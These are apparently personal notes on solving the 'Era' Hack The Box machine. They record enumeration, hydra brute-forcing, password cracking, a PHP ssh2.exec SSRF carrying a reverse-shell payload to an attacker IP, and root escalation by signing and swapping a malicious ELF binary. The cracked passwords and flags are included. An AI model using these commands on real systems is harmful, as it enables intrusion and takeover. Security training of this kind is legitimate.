# Enumeration

| Property              | Value        |
| --------------------- | ------------ |
| IP                    |              |
| OS family             |              |
| Ports                 | 21,80        |
| Domain                |              |
| Hostname              |              |
| Web server            | nginx 1.18.0 |
| Web server language   |              |
| Web server frameworks |              |

## Foothold
Initial enumeration
- Interesting ports: FTP, HTP

FTP
- vsftpd 3.0.5
- Can't login as `anonymous`

HTTP
- Added era.htb to /etc/hosts -> try DNS busting
- Page shows users and mail for `support@era.htb`
- Contact form might be used for XSS or other shenanigans -> contact form is not operational
- `feroxbuster` doesn't find much except a JS library I don't know: /js/fancybox
	- Also finds http://era.htb/js/fancybox/jquery.fancybox.css, which shows version v2.1.4
	- Also finds jquery 1.11.0, but I don't think it'll help much
- Wappalyzer finds framework `Modernizr`
- Can't find shit -> maybe try dirbusting the patterns found in the listed files with `feroxbuster --url http://era.htb --wordlist img_pattern_wordlist.txt`
	- Patterns
		- /img/team_pic1.jpg
		- /ing/portfolio_pic1.jpg
		- /img/1.jpg
		- /img/client_logo1.png
	- The 4 logos on the page are actually client_logo1,2,3,5.png, but client_logo4.png is a smaller version of the Samsung logo

file.era.htb enum
- PHP used. Have to be logged in for most functionality.
- http://file.era.htb/security_login.php can be used for user enum since it says "user not found"
	- Code says we'll be redirected to /manage.php on successful login
	- None of the usernames we crafted earlier is valid
- `feroxbuster --url http://file.era.htb --wordlist $DIRBBIG -x php,txt,html` finds...
	- LICENSE, implying we might be able to find the web framework and its version
	- Several false positives
	- download.php
	- /files 
	- /register.php -> can register duncan:duncanisgoed
	- /reset.php -> can reset security questions for other users if we have a username
	- /layout.php
- Can upload files resulting in a download link. Tested to get `http://file.era.htb/download.php?id=8747` -> try `feroxbuster for more IDs`
	- `gobuster fuzz` to find /download.php?id=54 and/download.php?id=150
	- Got signing.zip and site-backup.zip
		- site-backup: found sqlite3 file including user hashes and security questions for admin_ef01cab31aa: Maria, Oliver, Ottawa
		- admin hash is hard to crack, but others have different hash algs so might be possible
			- yuri:mustang
		- Burp sniper attack for security_logon.php confirms that all found DB users exist
	- /files/site-backup-30-08-24.zip exists, so maybe later we can browse more with that pattern if we can get access
- Try to update security questions for other users and log in as admin_ef01cab31aa
	- admin_ef01cab31aa: Maria, Oliver, Ottawa -> answers are now incorrect though

download.php Server-Side Request Forgery (SSRF) vulnerability
- `$fetched = contactDB("SELECT * FROM files WHERE fileid='$reqFile';", 1);` means we can set `$fetched` to whatever we want by changing a filename or uploading it ourselves -> we set the `id` parameter in the download URL
- Some shady comment: `BETA (Currently only available to the admin) - Showcase file instead of downloading it` 
- Can browse to `http://file.era.htb/download.php?id=54&show=true` and see "Opening: files/site-backup-30-08-24.zip Resource id #2"
- The actual vulnerable variable is `$format`
- SSRF RCE using PHP stream: `http://file.era.htb/download.php?id=54&show=true&format=ssh2.exec://yuri:mustang@127.0.0.1/bash%20-c%20"bash%20-i%20>%26%20%2Fdev%2Ftcp%2F10.10.14.113%2F443%200%3E%261%22;` -> `http://file.era.htb/download.php?id=54&show=true&format=ssh2.exec://yuri:mustang@127.0.0.1/bash -c "bash -i >& /dev/tcp/10.10.14.113/443 0>&1";`
`

FTP login retry
- Can now log in as `yuri`:`mustang` with  -> `ftp ftp://yuri:mustang@era.htb` -> no useful files as far as I can tell

Commands
```bash
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
curl -I $ip  # Redirected, so add era.htb to /etc/hosts
feroxbuster --url http://era.htb --wordlist $DIRBBIG -x txt  # Finds /js/fancybox
feroxbuster --url http://era.htb --wordlist img_pattern_wordlist.txt

# Attempting FTP bruteforce
hydra -L users.txt -P $ROCKYOU -t 3 era.htb ftp  # Try FTP brute-force using the user names from the web page -> didn't find anything
hydra -l support -P /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt -t 5 era.htb ftp

# DNS subdomain bruteforcing
gobuster dns -d era.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt  # `gobuster dns` is too slow -> use dnsx or ffuf instead
gobuster vhost -u http://era.htb -w $SUBDOMS100k --append-domain era.htb  # Finds file.era.htb

feroxbuster --url http://file.era.htb --wordlist $DIRBBIG -x php,txt,htm --filter-lines 0  # Finds several .php pages, including /register.php and /download.php
# Play around with the site to find more URLs and info
gobuster fuzz --url 'http://file.era.htb/download.php?id=FUZZ' --wordlist nums.txt -c 'PHPSESSID=2u6f8cn1t48ua1putn0ncqlndc' --exclude-length 7686
unzip *.zip  # signing.zip and site-backup.zip
sqlite3 filedb.sqlite  # .tables and SELECT * from users;
john --wordlist=$ROCKYOU yurihash.txt
john --wordlist=$ROCKYOU erichash.txt

ftp ftp://yuri:mustang@era.htb
wget -r ftp://yuri:mustang@era.htb

# Finding vuln in PHP files
opengrep scan -f opengrep-rules/php/ downloads/site_backup

# Get shell by going to http://file.era.htb/download.php?id=54&show=true&format=ssh2.exec://yuri:mustang@127.0.0.1/bash%20-c%20"bash%20-i%20>%26%20%2Fdev%2Ftcp%2F10.10.14.113%2F443%200%3E%261%22;
```

## Privilege escalation

| Property       | Value               |
| -------------- | ------------------- |
| Internal ports |                     |
| Processes      |                     |
| Architecture   |                     |
| Kernel version | 5.15.0-143-generic  |
| OS name        | Ubuntu 22.04.05 LTS |
| Mounts         |                     |
| Hostname       |                     |
Logged in as `yuri`
- Switch to `eric`, whose password we were able to crack earlier as well
- `id` to find an interesting group called ``
- `find / -group devs -perm -g=w -type f 2>/dev/null` -> the devs group can write to both files available in /opt/AV/periodic-checks
	- `monitor` is an ELF binary
	- status.log logs results
	- Both files are owned by `root`
	- Tried to replace `monitor` with `revy`, but the status.log report says `[ERROR] Executable not signed. Tampering attempt detected. Skipping.`
	- Download `monitor` and open it in Ghidra to check the signing procedure?
- Found ELF signing tool online by Googling "github sign elf with pem": https://github.com/NUAA-WatchDog/linux-elf-binary-signer
	- `./elf-sign sha256 key.pem key.pem evilmonitor signedevilmonitor`
	- Should have included the `.text_sig` ELF section in my search -> custom section doesn't mean it's a completely custom-made concept for the box, could also just be an implementation of a tool like in this case

Commands
```bash
su eric  # Password: america
cat /home/eric/user.txt
cat /etc/group  # Interesting groups: devs, netdev
id  # eric is in the "devs" group
find / -group devs -perm -g=w -type f 2>/dev/null  # Files writable by devs

# /opt/AV/periodic-checks/status.log says my file has an invalid signature
readelf -S monitor  # Finds a section called `.text_sig`
readelf -x .text_sig monitor  # Confirms there's a certificate here

# Creating a custom signature for revy.elf
openssl dgst -sha256 -sign key.pem -out text_sig.bin revy.elf
objcopy --add-section .text_sig=text_sig.bin --set-section-flags .text_sig=contents,alloc,load,readonly,data revy.elf sigrevy.elf

# Have to build a binary from scratch and execute /tmp/revy from there
gcc revy.c -o evilmonitor -Wno-error=implicit-function-declaration  # On target
wget http://10.129.228.110:13337/evilmonitor  # python3 http server on target
openssl dgst -sha256 -sign key.pem -out text_sig.bin evilmonitor
objcopy --add-section .text_sig=text_sig.bin --set-section-flags .text_sig=contents,alloc,load,readonly,data evilmonitor sigevilmonitor

# Didn't work right, so get online tool to sign ELF binaries
./elf-sign sha256 key.pem key.pem evilmonitor signedevilmonitor
readelf -x .text_sig signedevilmonitor  # Looking good
# On target
wget http://10.10.14.113/signedevilmonitor -O /tmp/signedevilmonitor
chmod +x /tmp/signedevilmonitor
chmod +x /tmp/revy
cp /tmp/signedevilmonitor /opt/AV/periodic-checks/monitor
cat /root/root.txt
```
# Data
Users

| Username | Password  | Hash | Email | Comments |
| -------- | --------- | ---- | ----- | -------- |
| yuri     | `mustang` |      |       |          |
| eric     | `america` |      |       |          |
|          |           |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | edbb0b541e7b7ee81470b9a8562f37f6 |
| -------- | -------------------------------- |
| root.txt | e670f7e35248a47f23123af3126b85ed |
# Lessons learned
Misc
- Do both `dns` and `vhost` brute-forcing -> start with `vhost` because it's faster
- Whenever you get webapp source code files and they're custom-written, check them for exploits both yourself and with an automated tool like `opengrep` or the VS Code Snyk extension
	- opengrep rules: https://github.com/opengrep/opengrep-rules.git
	- TODO: write `tldr` entry for `opengrep`
- TODO: study PHP streams for RCE in specific scenarios
- Search for suitable online tools online first, e.g., for the ELF signing thing for this box
